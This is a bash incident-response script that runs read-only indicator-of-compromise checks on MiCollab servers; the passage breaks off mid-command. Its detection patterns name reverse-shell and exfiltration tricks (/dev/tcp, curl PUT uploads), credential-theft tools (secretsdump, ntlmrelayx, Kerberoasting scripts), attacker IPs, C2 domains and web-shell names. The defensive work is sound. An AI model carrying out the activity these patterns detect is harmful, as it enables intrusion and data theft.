#!/bin/bash
#------------------------------------------------------------------------------
# micollab-ioc-check.sh  v2.0  (2026-12-29)
#
# Read-only compromise check for Mitel MiCollab (MSL) servers. It uses:
#   [A] the indicators and artifacts published by Accenture APEX Labs for the
#       MISA-2026-0012 (AWV) exploitation campaign:
#       "When patch day comes too late: MiCollab flaws exploited before disclosure"
#       https://accenture.github.io/cyber-intelligence/micollab-exploitation/
#   [I] indicators from incident response on compromised MiCollab servers (Dec
#       2026): .awvc cron beacon, awvhelp.jsp web shell, NuPoint
#       installRecordingFile injection, fake collaboration servers whose
#       certificate name is a shell command (root), Node.js root backdoor and
#       every place it starts from (cron.d, systemd, .bashrc), crypto-miner.
#   [M] the MSL security checks used on site: installed packages, recent logins,
#       root password logins and their sources, "PWD=/etc" entries in the
#       secure logs, script files in /tmp, and Server Manager's
#       "Secure shell access" set to "Allow public access (entire Internet)".
#
# What Accenture reports: exploitation through the AWV component (web shell
# /pictures/*/shell.asp?c=...) from 15 Nov 2026 at one victim, a second victim
# calling the actor's server from 9 Nov, root within 30 minutes, the LDAP
# connector's credentials used against domain controllers, Kerberoasting, and
# data uploaded to 204.76.203.204 with HTTP PUT to /bkup/.
#
# By default every log the server still holds is searched, from its first
# line. --since narrows the window.
#
# The script changes NOTHING on the server. It writes only to its output
# directory (default /root/micollab-ioc-<host>-<time>/) and packs that into a
# .tar.gz for your incident-response team.
#
# A clean result does NOT prove the server was not compromised: Accenture
# reports that the actor reset the system logs and filtered its web-shell
# requests out of the web server, error and admin logs, and that the
# exploitation passed through a reverse proxy. Hunt the upstream proxy / MBG /
# WAF logs too (--log-dir), and the domain controllers (see the checklist at the
# end of the report).
#
# Usage (as root on the MiCollab server):
#   bash micollab-ioc-check.sh [--since YYYY-MM-DD] [--trusted-ip IP]... [--out DIR] [--log-dir DIR]... [--history-lines N] [--quick]
#   --since          only hunt from this date (default: all available logs)
#   --trusted-ip IP  an address your own engineers / monitoring log in from.
#                    Root logins from public addresses not listed are flagged.
#                    Can be given more than once.
#   --log-dir DIR    extra directory of web logs to hunt in, e.g. a copy of the
#                    MBG's or reverse proxy's logs. Can be given more than once.
#   --history-lines N  shell history commands shown per file (default 100,
#                    0 = all). All of them are saved in the evidence folder.
#   --quick          skip the whole-filesystem search for web-shell file names
#   --force          run on a host without MiCollab (log review only)
#
# Exit codes: 0 nothing found, 1 warnings only, 2 high, 3 critical, 9 error
#------------------------------------------------------------------------------
set -u
export LC_ALL=C
VERSION="2.0"
PROG=${0##*/}
SOURCE_URL="https://accenture.github.io/cyber-intelligence/micollab-exploitation/"

usage() {
  cat <<EOU
$PROG v$VERSION - MiCollab compromise check: Accenture APEX Labs' indicators
  ($SOURCE_URL) and the MSL security checks

Usage (as root): bash $PROG [--since YYYY-MM-DD] [--trusted-ip IP]... [--out DIR] [--log-dir DIR]... [--history-lines N] [--quick] [--force]
  --since          only hunt from this date (default: all available logs)
  --trusted-ip IP  an address your engineers / monitoring log in from; repeatable
  --out DIR        output directory (default /root/micollab-ioc-<host>-<time>)
  --log-dir DIR    extra web logs to hunt in (MBG / reverse proxy / WAF copies); repeatable
  --history-lines N  history commands shown per file (default 100, 0 = all)
  --quick          skip the whole-filesystem search for web-shell file names
  --force          run on a host without MiCollab (log review only)
Exit codes: 0 nothing found, 1 warnings, 2 high, 3 critical, 9 error
EOU
}

SINCE=""
OUT=""
EXTRA_LOG_DIRS=()
TRUSTED_IPS=()
HIST_LINES=100
QUICK=0
FORCE=0

while [ $# -gt 0 ]; do
  case "$1" in
    --since)      SINCE="$2"; shift 2 ;;
    --trusted-ip) TRUSTED_IPS+=("$2"); shift 2 ;;
    --out)        OUT="$2"; shift 2 ;;
    --log-dir)    EXTRA_LOG_DIRS+=("$2"); shift 2 ;;
    --history-lines) HIST_LINES="$2"; shift 2 ;;
    --quick)      QUICK=1; shift ;;
    --force)      FORCE=1; shift ;;
    -h|--help)    usage; exit 0 ;;
    *) echo "Unknown option: $1 (see --help)" >&2; exit 9 ;;
  esac
done

case "$HIST_LINES" in ''|*[!0-9]*) echo "Bad --history-lines: $HIST_LINES (a number, 0 = all)" >&2; exit 9 ;; esac
if [ -n "$SINCE" ]; then
  date -d "$SINCE" >/dev/null 2>&1 || { echo "Bad --since date: $SINCE" >&2; exit 9; }
  SINCE_EPOCH=$(date -d "$SINCE" +%s)
  WINDOW="from $SINCE"
else
  SINCE_EPOCH=0          # every log line, however old
  WINDOW="all available logs"
fi
[ "$(id -u)" -eq 0 ] || { echo "Run as root." >&2; exit 9; }
# Time arithmetic needs GNU awk (mktime/strftime). MSL ships it as awk/gawk.
AWK=""
for a in gawk awk; do
  command -v "$a" >/dev/null 2>&1 && "$a" 'BEGIN{exit !(mktime("2026 01 01 00 00 00")>0 && strftime("%Y",0)!="")}' 2>/dev/null && { AWK=$a; break; }
done
[ -n "$AWK" ] || { echo "GNU awk (gawk) is required." >&2; exit 9; }

HOST=$(hostname -s 2>/dev/null || hostname)
STAMP=$(date +%Y%m%d-%H%M%S)
OUT=${OUT:-/root/micollab-ioc-$HOST-$STAMP}
EV="$OUT/evidence"
mkdir -p "$EV" || { echo "Cannot create $OUT" >&2; exit 9; }
chmod 700 "$OUT"
REPORT="$OUT/report.txt"
FINDINGS="$OUT/findings.csv"
echo "level,check,detail" > "$FINDINGS"
: > "$REPORT"

#------------------------------------------------------------------------------
# Accenture APEX Labs indicators (re-fanged for matching)
#------------------------------------------------------------------------------
# Actor servers. Hunt from: .204 2026-11-06, .216 2026-11-12. Earlier activity
# involving these addresses belongs to earlier tenants, not this actor.
IOC_IP_RE='204\.76\.203\.(204|216)'
# Name in the actor's TLS certificate (DNS from 2026-11-08) and the actor's
# Cloudflare quick tunnel (test uploads on 2026-11-16)
IOC_DOMAIN_RE='204-76-203-204\.sslip\.io|freeware-peter-desktop-parker\.trycloudflare\.com'
# Exfiltration (PUT, returns 201) and tool-download paths on the actor server
IOC_PATH_RE='/bkup/|/bkdl/'
# IP-echo services used to check egress, and quick tunnels
EGRESS_RE='api\.ipify\.org|ifconfig\.me|trycloudflare\.com'
# JDBC drivers downloaded from Maven Central for the database-dump tooling
MAVEN_RE='repo1\.maven\.org'
JDBC_RE='jdbc|mysql-connector|postgresql-[0-9]|mssql-jdbc|ojdbc|mariadb-java'
# Certificate on TCP/443 of both actor servers (for network tools, not the host)
IOC_CERT_SHA256="df2184dda5ca97d0c8589640ac1eb9392dfab8cc990f51949099ce757f47397f"
IOC_JARM="1dd40d40d00040d00042d43d000000e1ea2a807a629b496b664cf07ad7c08d"
# Tooling and staging in /tmp
IOC_TOOL_FILE_RE='(^|/)(roast[^/]*\.py|mkccache\.py|testcreds2?\.py|relay_one\.exp|relay\.py|[^/]*_batch_[^/]*\.tgz)$'
# [M] Script names left in /tmp on a compromised MSL server (field checklist):
# c.sh c2.sh if.sh r1-r20.sh z1-z23.sh a_scan.py bn.py h3-h8.py
# i26711_dump/last/probe.py p1-p3.py ssb.py. Matched only directly in a temp dir.
IOC_TMP_SCRIPT_RE='^/(tmp|var/tmp|dev/shm)/((c2?|if|r[0-9]+|z[0-9]+)\.sh|(a_scan|bn|h[0-9]+|i26711_[a-z]+|p[0-9]+|ssb)\.py)$'
# Tools the actor ran on the MiCollab server (Impacket scripts included)
TOOL_RE='(^|[/ ])(smbclient|ldapsearch|expect|sshpass|impacket[^ ]*|GetUserSPNs(\.py)?|secretsdump(\.py)?|ntlmrelayx(\.py)?)( |$)'

#------------------------------------------------------------------------------
# [I] Indicators from incident response on compromised MiCollab servers
#     (Dec 2026): a NuPoint/AWC dropper with a per-minute cron beacon (.awvc),
#     the awvhelp.jsp web shell, and root through fake collaboration servers
#     whose TLS certificate name is a shell command, then a Node.js backdoor
#     in a hidden folder under /root/.local/share.
#------------------------------------------------------------------------------
# Root operator / backdoor C2 (81.90.25.0/24), beacon C2, payload server, SSH
# pivot hosts of an earlier actor, a later backdoor C2 (93.152.216.37), root
# operators that hosted the fake collaboration servers (192.166.82.47,
# 2.27.13.112) or ran a rogue conference session (144.31.215.48), and the
# crypto-miner's pool (69.30.202.30)
IR_IP_RE='81\.90\.25\.[0-9]{1,3}|216\.203\.20\.197|168\.100\.9\.153|91\.210\.109\.234|45\.150\.109\.247|93\.152\.216\.37|192\.166\.82\.47|(^|[^0-9.])2\.27\.13\.112|144\.31\.215\.48|69\.30\.202\.30'
# Backdoor C2 domains and the Ethereum wallet that writes the current one on
# chain, where the backdoor reads it: aptinyourhousebaby.shop from 2026-12-06,
# hurricanehomeprep.org from 2026-12-24 (reported to ThreatFox as EtherRAT).
# It can change again; the wallet address is the more lasting string. Wallet:
# 0x87672e84c9A96194642d1Dd2B7bB56359B567a1c, matched in any letter case and
# with or without the 0x, as code and Ethereum requests write it both ways
IR_DOMAIN_RE='aptinyourhousebaby\.shop|hurricanehomeprep\.org|87672[eE]84[cC]9[aA]96194642[dD]1[dD][dD]2[bB]7[bB][bB]56359[bB]567[aA]1[cC]'
# Sources that exploited, or tried to exploit, AWC / NuPoint (not Tor exits,
# which are shared)
IR_EXPLOIT_SRC_RE='^(192\.166\.82\.47|2\.27\.13\.112|144\.31\.215\.48|178\.83\.181\.79|172\.245\.111\.124|202\.133\.197\.18|136\.0\.246\.13|81\.90\.25\.[0-9]+|217\.156\.67\.106|185\.233\.166\.156|66\.232\.121\.113|204\.8\.96\.76|13\.140\.168\.109|23\.234\.72\.68|202\.67\.47\.27|45\.194\.92\.59|31\.220\.79\.206|38\.55\.97\.105|193\.24\.211\.122|178\.239\.16\.43|77\.91\.71\.3|5\.188\.86\.198|192\.255\.151\.208|5\.182\.206\.39|5\.104\.73\.212)$'
# Beacon, web shell, staging and result file names
IR_FILE_RE='(^|/)(xmrig|\.mtl28_[0-9a-f]+/.*|\.awvc|\.awvres|\.awvm|\.awvo\.[0-9]+|awvr\.[0-9]+|\.?awvhelp\.jsp|\.ns3q|\.f2f\.sh|f2f\.log|\.t\.sh|\.t\.log|\.?s[12]\.sh|s[12]\.run|zzres\.txt|zs4_[^/]*\.txt|k8884\.sh|k8675\.sh|p52bae4cb\.shtml|pfc7d2ece\.shtml|o74618\.txt|o30342\.txt|o96561\.txt)$'
# Root Node.js backdoor: folder, script, config, service and autostart names
IR_BACKDOOR_RE='(^|/)(\.7d1ulz6g|\.92au5uib|\.vp1pwrzu|\.z0s7pkdl|\.xk0c535syg\.js|\.ceqd2ipxv4\.js|\.aekcdowh957v|\.97pnhrqlqt\.js|\.6law8tepa8\.js|\.7ug2agzgayn1|\.32e057|\.367a3f|(7826691f5eba|7e4d0f33441e|1c08648b4888|c1e2ed306d9a|0299e5b58b7a)\.service|(6dd67c1f3fd6|e4f4f6e11af6|f543464d456c|223dbd6e2181|5998572cb9f6)\.desktop)$'
IR_BACKDOOR_STR='\.7d1ulz6g|\.92au5uib|\.xk0c535syg|\.ceqd2ipxv4|\.97pnhrqlqt|\.6law8tepa8'
# The dropper's SSH key (comment awv-persist)
IR_SSH_KEY='AAAAC3NzaC1lZDI1NTE5AAAAIBayirQ3BpSyIrITRYKFZKAe88LnRNmRPvHLAhfmaFHb'
# The same random-name shapes, for new installs (only matched inside the
# folders the actor used): backdoor folder ~/.local/share/.<8 a-z0-9 with a
# digit>, loader/backdoor .<10 a-z0-9>.js, 12-hex .service / .desktop, and AWC
# slides files k<4 digits>.sh, p<8 hex>.shtml, o<5 digits>.txt
IR_RAND_DIR_PATH='/\.local/share/\.[a-z0-9]*[0-9][a-z0-9]*(/|$)'
IR_RAND_UNIT_RE='/[0-9a-f]{12}\.(service|desktop)$'
IR_RAND_SLIDES_RE='/(k[0-9]{4}\.sh|p[0-9a-f]{8}\.shtml|o[0-9]{5}\.txt)$'
# Strings in crontabs, logs and history: the beacon, the web shell, the SSH
# key comment, and the C2 URL paths
IR_STR_RE='\.awvc|awvhelp\.jsp|awv-persist|/beat\?h=|/f/(master|s1|s2|scan3|files2|tch)\.sh'
# Crypto-miner run as npmsoap from /tmp/.mtl28_<hex>/ (xmrig, .g.sh, cfg.json)
IR_MINER_RE='(^|[/ ])xmrig|\.mtl28_|stratum\+(tcp|ssl)://'
# Anything of the actors' inside a file that starts programs (crontabs, systemd
# units, shell startup files)
IR_PERSIST_RE="$IR_STR_RE|$IR_BACKDOOR_STR|$IR_RAND_DIR_PATH|$IR_IP_RE|$IR_DOMAIN_RE|$IOC_IP_RE|$IR_MINER_RE"
# Shell history / command lines worth flagging
CMD_RE="$IR_IP_RE|$IR_DOMAIN_RE|$IR_STR_RE|$IR_BACKDOOR_STR|$IOC_IP_RE|$IOC_DOMAIN_RE|$IOC_PATH_RE|$EGRESS_RE|$MAVEN_RE|/dev/tcp/|nohup |curl[^|;]*(-T|--upload-file|-X ?PUT)|smbclient|ldapsearch|sshpass|(^|[|;&(] *)expect |impacket|GetUserSPNs|roast[a-z]*\.py|mkccache|testcreds|relay_one|relay\.py|a_scan\.py|i26711_|ssb\.py"

#------------------------------------------------------------------------------
# Output helpers
#------------------------------------------------------------------------------
if [ -t 1 ]; then
  C_CRIT=$'\e[1;41;97m'; C_HIGH=$'\e[1;31m'; C_WARN=$'\e[1;33m'; C_OK=$'\e[32m'; C_INFO=$'\e[36m'; C_H=$'\e[1;37;44m'; C_0=$'\e[0m'
else
  C_CRIT=""; C_HIGH=""; C_WARN=""; C_OK=""; C_INFO=""; C_H=""; C_0=""
fi
N_CRIT=0; N_HIGH=0; N_WARN=0

say()     { printf '%s\n' "$*" | tee -a "$REPORT"; }
section() { printf '\n%s %s %s\n' "$C_H" "$*" "$C_0"; printf '\n=== %s ===\n' "$*" >> "$REPORT"; }
finding() {  # level check message
  local lvl=$1 chk=$2; shift 2; local msg="$*" col=""
  case $lvl in
    CRIT) col=$C_CRIT; N_CRIT=$((N_CRIT+1)) ;;
    HIGH) col=$C_HIGH; N_HIGH=$((N_HIGH+1)) ;;
    WARN) col=$C_WARN; N_WARN=$((N_WARN+1)) ;;
    OK)   col=$C_OK ;;
    *)    col=$C_INFO ;;
  esac
  printf '%s[%-4s]%s %s: %s\n' "$col" "$lvl" "$C_0" "$chk" "$msg"
  printf '[%-4s] %s: %s\n' "$lvl" "$chk" "$msg" >> "$REPORT"
  [ "$lvl" = OK ] || printf '%s,%s,"%s"\n' "$lvl" "$chk" "${msg//\"/\'}" >> "$FINDINGS"
}
sample() {  # print up to N lines of a file, indented
  local f=$1 n=${2:-5}
  [ -s "$f" ] || return 0
  head -n "$n" "$f" | cut -c1-300 | sed 's/^/        /' | tee -a "$REPORT"
  local t; t=$(wc -l < "$f")
  [ "$t" -gt "$n" ] && say "        ... $((t-n)) more in ${f#$OUT/}"
  return 0
}
have() { command -v "$1" >/dev/null 2>&1; }
# Progress on the terminal only (stderr, overwritten in place); never in the report
PROG_TTY=0; [ -t 2 ] && PROG_TTY=1
PROG_COLS=$( (tput cols) 2>/dev/null ); PROG_COLS=${PROG_COLS:-80}
progress() {  # label i n [item]
  [ "$PROG_TTY" = 1 ] || return 0
  local s; s=$(printf '  %s: %d/%d (%d%%) %s' "$1" "$2" "$3" $(( $2 * 100 / ($3 > 0 ? $3 : 1) )) "${4##*/}")
  printf '\r\e[K%s' "${s:0:$((PROG_COLS - 1))}" >&2
}
working() { [ "$PROG_TTY" = 1 ] && printf '\r\e[K  %s ...' "$1" >&2; return 0; }
progress_done() { [ "$PROG_TTY" = 1 ] && printf '\r\e[K' >&2; return 0; }
ftype() { if have file; then file -b -- "$1" 2>/dev/null; else echo "unknown (no file command)"; fi; }
sock() {  # socket table without header, with owning process
  if have ss; then ss -tanp 2>/dev/null | tail -n +2
  else netstat -tanp 2>/dev/null | tail -n +3; fi
}
SELF_PIDS=" $$ $PPID "
newer_than_since() { [ "$(stat -c %Y -- "$1" 2>/dev/null || echo 0)" -ge "$SINCE_EPOCH" ]; }
preserve() {  # copy a suspicious file into the evidence folder (never executed)
  local f=$1
  [ -f "$f" ] || return 0
  mkdir -p "$EV/files"
  cp -p --parents -- "$f" "$EV/files/" 2>/dev/null
  sha256sum -- "$f" >> "$EV/files/SHA256SUMS" 2>/dev/null
  stat -c '%n|size=%s|owner=%U:%G|mode=%A|mtime=%y|ctime=%z' -- "$f" >> "$EV/files/STAT" 2>/dev/null
}
# Read every log file, whether compressed or not
zcat_all() {
  local f
  for f in "$@"; do
    case "$f" in
      *.gz)  gzip -dc -- "$f" 2>/dev/null ;;
      *.bz2) bzip2 -dc -- "$f" 2>/dev/null ;;
      *.xz)  xz -dc -- "$f" 2>/dev/null ;;
      *)     cat -- "$f" 2>/dev/null ;;
    esac
  done
}
# grep every log for a regex; output "file:line:text"
grep_logs() {  # regex outfile [label]
  local f i=0
  for f in "${ALLLOGS[@]+"${ALLLOGS[@]}"}"; do
    i=$((i+1)); progress "${3:-Searching logs}" "$i" "${#ALLLOGS[@]}" "$f"
    zcat_all "$f" | grep -E -n -- "$1" | sed "s|^|${f}:|"
  done > "$2" 2>/dev/null
  progress_done
}

#------------------------------------------------------------------------------
# 0. System
#------------------------------------------------------------------------------
section "0. System"
DB_CMD=""
for c in /sbin/e-smith/db /usr/sbin/db db; do have "$c" && { DB_CMD=$c; break; }; done
MasVersion=""
[ -n "$DB_CMD" ] && MasVersion=$("$DB_CMD" configuration getprop sysconfig MasVersion 2>/dev/null)
[ -z "$MasVersion" ] && have config && MasVersion=$(config getprop sysconfig MasVersion 2>/dev/null)
if [ -z "$MasVersion" ] && [ "$FORCE" -eq 0 ]; then
  echo "This does not look like a MiCollab (MSL) server (no MasVersion). Use --force to review logs only." >&2
  exit 9
fi
say "Script          : $PROG v$VERSION"
say "Indicators      : [A] Accenture APEX Labs, $SOURCE_URL; [M] MSL security checks; [I] incident response on compromised MiCollab servers (Dec 2026)"
say "Host            : $(hostname -f 2>/dev/null || hostname)"
say "MiCollab        : ${MasVersion:-unknown}"
say "OS / kernel     : $(cat /etc/redhat-release 2>/dev/null) / $(uname -r)"
say "Now             : $(date '+%Y-%m-%d %H:%M:%S %Z')   Up since: $(uptime -s 2>/dev/null)"
say "Hunt window     : $WINDOW"
say "Output          : $OUT"
{ uname -a; uptime; df -h; ip -o addr 2>/dev/null; } > "$EV/system.txt" 2>&1

#------------------------------------------------------------------------------
# 1. Exposure (context, not compromise)
#    Accenture: every internet-facing MiCollab on 10.3.0.18 or earlier was
#    exploitable; the actor was active from 9 Nov 2026, before the patch
#    (KB000129195, awc-audio-newupg 10.3.0.8-1) existed.
#------------------------------------------------------------------------------
section "1. Exposure"
if rpm -q awc-audio-newupg >/dev/null 2>&1; then
  awv=$(rpm -q --qf '%{VERSION}-%{RELEASE} %{INSTALLTIME}\n' awc-audio-newupg | sort -V | tail -n1)
  awv_vr=${awv% *}; awv_epoch=${awv#* }
  awv_when=$(date -d "@$awv_epoch" '+%Y-%m-%d %H:%M')
  if [ "$(printf '%s\n%s\n' "$awv_vr" "10.3.0.8-1" | sort -V | head -n1)" = "10.3.0.8-1" ]; then
    finding OK PATCH "awc-audio-newupg $awv_vr installed $awv_when (MISA-2026-0012 fix, KB000129195)"
    if [ "$awv_epoch" -gt "$(date -d 2026-11-09 +%s)" ]; then
      finding INFO PATCH "Patched after the actor became active (9 Nov 2026). Accenture: a patched server may already be compromised. Exposure window: 2026-11-09 to $awv_when."
    fi
  else
    finding HIGH PATCH "awc-audio-newupg $awv_vr is older than the MISA-2026-0012 fix (10.3.0.8-1): AWV is exploitable by this actor."
  fi
else
  finding INFO PATCH "awc-audio-newupg not installed (no AWV component found)"
fi

#------------------------------------------------------------------------------
# 2. Logs in scope
#------------------------------------------------------------------------------
section "2. Logs in scope"
WEBLOGS=()
while IFS= read -r f; do WEBLOGS+=("$f"); done < <(
  {
    ls -1d /var/log/httpd/*access* /var/log/httpd/*ssl_request* 2>/dev/null
    find /var/log /usr/share /opt /usr/local -maxdepth 7 -type f \
         \( -name 'localhost_access_log*' -o -name '*access_log*' -o -name 'access.log*' \) 2>/dev/null
    for d in "${EXTRA_LOG_DIRS[@]+"${EXTRA_LOG_DIRS[@]}"}"; do
      find "$d" -type f \( -iname '*access*' -o -iname '*request*' -o -iname '*.log*' \) 2>/dev/null
    done
  } | sort -u )
ALLLOGS=()
while IFS= read -r f; do ALLLOGS+=("$f"); done < <(find /var/log -type f -size -2G 2>/dev/null | sort; for d in "${EXTRA_LOG_DIRS[@]+"${EXTRA_LOG_DIRS[@]}"}"; do find "$d" -type f; done)

printf '%s\n' "${WEBLOGS[@]+"${WEBLOGS[@]}"}" > "$EV/weblogs-in-scope.txt"
say "Web access logs : ${#WEBLOGS[@]} file(s) (list in evidence/weblogs-in-scope.txt)"
say "All logs        : ${#ALLLOGS[@]} file(s)"
[ ${#WEBLOGS[@]} -eq 0 ] && finding HIGH LOGS "No web access logs found. Web hunting is impossible on this host. Use --log-dir with proxy/MBG/WAF logs."
[ ${#EXTRA_LOG_DIRS[@]} -eq 0 ] && finding INFO LOGS "No --log-dir given. Accenture: the exploitation passed through a reverse proxy and the actor filtered its requests from the local logs. Hunt the proxy/MBG/WAF logs too."

# One combined, normalised copy of all web requests: epoch|ip|method|uri|status|ua|file
WEBALL="$EV/web-requests.psv"
if [ ${#WEBLOGS[@]} -gt 0 ]; then
  i=0
  for f in "${WEBLOGS[@]}"; do
    i=$((i+1)); progress "Reading web logs" "$i" "${#WEBLOGS[@]}" "$f"
    zcat_all "$f" | "$AWK" -v F="${f##*/}" -v IPRE='^([0-9]+[.][0-9]+[.][0-9]+[.][0-9]+|[0-9a-fA-F]*:[0-9a-fA-F:.]+)$' '
      BEGIN{ split("Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec",m," "); for(i=1;i<=12;i++) M[m[i]]=i }
      {
        ip=$1; ts=""
        if (match($0,/[0-9][0-9]\/[A-Z][a-z][a-z]\/[0-9][0-9][0-9][0-9]:[0-9][0-9]:[0-9][0-9]:[0-9][0-9]/)) {
          t=substr($0,RSTART,RLENGTH); split(t,a,/[\/:]/)
          ts=mktime(a[3]" "M[a[2]]" "a[1]" "a[4]" "a[5]" "a[6])
        }
        if ($1=="Time" && $2=="Taken:") {
          # MiCollab (/opt/intertel) access log, no quotes:
          # Time Taken: 44 127.0.0.1 08/Jul/2025:01:09:58 +0100 POST /ucs/json/JsonServlet HTTP/1.1 200 - 211 default task-431 user
          ip=$4; meth=$7; uri=$8; st=$10; ua=""
        } else {
          # "vhost IP - - [...]" (MSL combined with the virtual host first)
          if ($1 !~ IPRE && $2 ~ IPRE) ip=$2
          n=split($0,q,"\""); req=q[2]; ua=(n>=6)?q[6]:""
          split(req,r," "); meth=r[1]; uri=r[2]
          st=""; if (n>=3) { split(q[3],s," "); st=s[1] }
        }
        gsub(/\|/,"%7C",uri); gsub(/\|/,"%7C",ua)
        print ts "|" ip "|" meth "|" uri "|" st "|" ua "|" F
      }'
  done > "$WEBALL.tmp"
  working "Sorting $(wc -l < "$WEBALL.tmp") web requests"
  # The live access_log and its rotated copy can hold the same lines: count
  # each request once (same second, source, method, URI, status and UA)
  sort -t'|' -k1,1n "$WEBALL.tmp" | "$AWK" -F'|' '!seen[$1 FS $2 FS $3 FS $4 FS $5 FS $6]++' > "$WEBALL"
  web_dups=$(( $(wc -l < "$WEBALL.tmp") - $(wc -l < "$WEBALL") )); rm -f "$WEBALL.tmp"
  progress_done
  [ "$web_dups" -gt 0 ] && say "Duplicates      : $web_dups web log line(s) found in more than one file (live and rotated copy) counted once"
  bad=$(awk -F'|' '$1==""' "$WEBALL" | wc -l)
  if [ "$bad" -gt 0 ]; then
    awk -F'|' '$1==""{c[$7]++} END{for(f in c) print c[f], f}' "$WEBALL" | sort -rn > "$EV/weblogs-skipped-lines.txt"
    finding WARN LOGS "$bad web log line(s) with no readable date were skipped, in $(wc -l < "$EV/weblogs-skipped-lines.txt") file(s) (evidence/weblogs-skipped-lines.txt)"
    sample "$EV/weblogs-skipped-lines.txt" 5
  fi
  in_win=$(awk -F'|' -v s="$SINCE_EPOCH" '$1>=s' "$WEBALL" | wc -l)
  first=$(awk -F'|' '$1!=""{print $1; exit}' "$WEBALL"); last=$(tail -n1 "$WEBALL" | cut -d'|' -f1)
  say "Web requests    : $(wc -l < "$WEBALL") parsed, $in_win in the hunt window"
  [ -n "$first" ] && say "Web log span    : $(date -d "@$first" '+%F %T' 2>/dev/null) to $(date -d "@$last" '+%F %T' 2>/dev/null)"
  if [ -n "$SINCE" ] && [ -n "$first" ] && [ "$first" -gt "$SINCE_EPOCH" ]; then
    finding WARN LOGS "Web logs only start at $(date -d "@$first" '+%F %T'), after $SINCE. Part of the window cannot be checked."
  fi
else
  : > "$WEBALL"
fi
# Requests in the hunt window that match an awk condition, and a readable format
win() { "$AWK" -F'|' -v s="$SINCE_EPOCH" "\$1!=\"\" && \$1>=s && ($1)" "$WEBALL"; }
fmt() { "$AWK" -F'|' '{ printf "%s %-15s %-6s %s %s \"%s\" [%s]\n", strftime("%F %T",$1), $2, $3, $5, $4, $6, $7 }'; }

#------------------------------------------------------------------------------
# 3. Actor infrastructure in logs, connections and configuration
#------------------------------------------------------------------------------
section "3. Actor infrastructure"
grep_logs "$IOC_IP_RE|$IOC_DOMAIN_RE" "$EV/ioc-network-in-logs.txt" "Logs: actor IPs/domains (1/4)"
if [ -s "$EV/ioc-network-in-logs.txt" ]; then
  finding CRIT IOC-NET "Actor IP/domain (204.76.203.204/.216, 204-76-203-204.sslip.io, the trycloudflare tunnel) found in logs: $(wc -l < "$EV/ioc-network-in-logs.txt") lines. Check the dates: matches before 2026-11-06 (.204) or 2026-11-12 (.216) belong to earlier tenants."
  sample "$EV/ioc-network-in-logs.txt"
else
  finding OK IOC-NET "No actor IPs/domains in local logs"
fi
grep_logs "$IOC_PATH_RE" "$EV/ioc-paths-in-logs.txt" "Logs: /bkup/ /bkdl/ paths (2/4)"
[ -s "$EV/ioc-paths-in-logs.txt" ] && { finding WARN IOC-NET "/bkup/ or /bkdl/ (the actor's exfiltration and tool-download paths) in logs: check whether these go to the actor's server"; sample "$EV/ioc-paths-in-logs.txt"; }
grep_logs "$EGRESS_RE" "$EV/ioc-egress-services.txt" "Logs: egress services (3/4)"
# A request line naming the host ("CONNECT api.ipify.org:443", "GET http://api.ipify.org/")
# is someone on the Internet testing MiCollab as an open proxy, not MiCollab going out
PROXY_PROBE_RE="(CONNECT +($EGRESS_RE)|(GET|POST|HEAD) +https?://($EGRESS_RE))"
grep -Ev -- "$PROXY_PROBE_RE" "$EV/ioc-egress-services.txt" > "$EV/ioc-egress-real.txt"
grep -E -- "$PROXY_PROBE_RE" "$EV/ioc-egress-services.txt" > "$EV/ioc-egress-proxy-probes.txt"
if [ -s "$EV/ioc-egress-real.txt" ]; then
  finding HIGH IOC-NET "IP-echo (api.ipify.org, ifconfig.me) or Cloudflare quick tunnel (trycloudflare.com) in logs: the actor used these for egress checks and an alternate upload path"
  sample "$EV/ioc-egress-real.txt"
fi
[ -s "$EV/ioc-egress-proxy-probes.txt" ] && { finding INFO IOC-NET "$(wc -l < "$EV/ioc-egress-proxy-probes.txt") inbound open-proxy probe(s) naming api.ipify.org / ifconfig.me (Internet scanners, not MiCollab connecting out)"; sample "$EV/ioc-egress-proxy-probes.txt" 3; }
grep_logs "$MAVEN_RE" "$EV/ioc-maven.txt" "Logs: Maven downloads (4/4)"
[ -s "$EV/ioc-maven.txt" ] && { finding HIGH IOC-NET "repo1.maven.org in logs: the actor downloaded JDBC drivers from Maven Central for its database-dump tooling"; sample "$EV/ioc-maven.txt"; }

# [I] C2, payload server and backdoor indicators in every log under /var/log
# and the NuPoint / AWC logs (cron runs of .awvc, curl to the C2, the beacon)
IR_LOGS=(); for d in /usr/vm/log /usr/awc/log; do [ -d "$d" ] && while IFS= read -r f; do IR_LOGS+=("$f"); done < <(find "$d" -type f -size -2G 2>/dev/null); done
{ grep_logs "$IR_IP_RE|$IR_DOMAIN_RE|$IR_STR_RE|$IR_BACKDOOR_STR" "$EV/ir.tmp" "Logs: incident-response indicators"; cat "$EV/ir.tmp"
  for f in "${IR_LOGS[@]+"${IR_LOGS[@]}"}"; do zcat_all "$f" | grep -E -n -- "$IR_IP_RE|$IR_DOMAIN_RE|$IR_STR_RE|$IR_BACKDOOR_STR" | sed "s|^|${f}:|"; done
} 2>/dev/null | grep -Ev "^$OUT" > "$EV/ir-indicators-in-logs.txt"; rm -f "$EV/ir.tmp"
if [ -s "$EV/ir-indicators-in-logs.txt" ]; then
  finding CRIT IR-NET "Backdoor / beacon indicators in logs (81.90.25.x, 216.203.20.197, 168.100.9.153, .awvc, awvhelp.jsp, /beat?h=, /f/master.sh ...): $(wc -l < "$EV/ir-indicators-in-logs.txt") lines. Your own searches for these names (grep, ss) also match: check each line."
  sample "$EV/ir-indicators-in-logs.txt" 10
else
  finding OK IR-NET "No backdoor / beacon indicators (81.90.25.x, 216.203.20.197, 168.100.9.153, .awvc, awvhelp.jsp) in logs"
fi

sock > "$EV/connections.txt"
if grep -E -q "$IOC_IP_RE|$IR_IP_RE" "$EV/connections.txt"; then
  finding CRIT IOC-NET "LIVE connection (or one that just closed) to an actor server right now"; grep -E "$IOC_IP_RE|$IR_IP_RE" "$EV/connections.txt" | tr -s ' ' | tee -a "$REPORT"
else
  finding OK IOC-NET "No live connection to the actors' servers"
fi
grep -E -q "$IOC_IP_RE|$IOC_DOMAIN_RE|$IR_IP_RE|$IR_DOMAIN_RE" /etc/hosts /etc/resolv.conf 2>/dev/null && finding CRIT IOC-NET "Actor IP/domain in /etc/hosts or /etc/resolv.conf"
# Accenture: a victim's MiCollab held round-the-clock HTTPS to the actor server
awk '/ESTAB/ { if ($1=="tcp" || $1=="tcp6") print $5, $7; else print $5, $6 }' "$EV/connections.txt" \
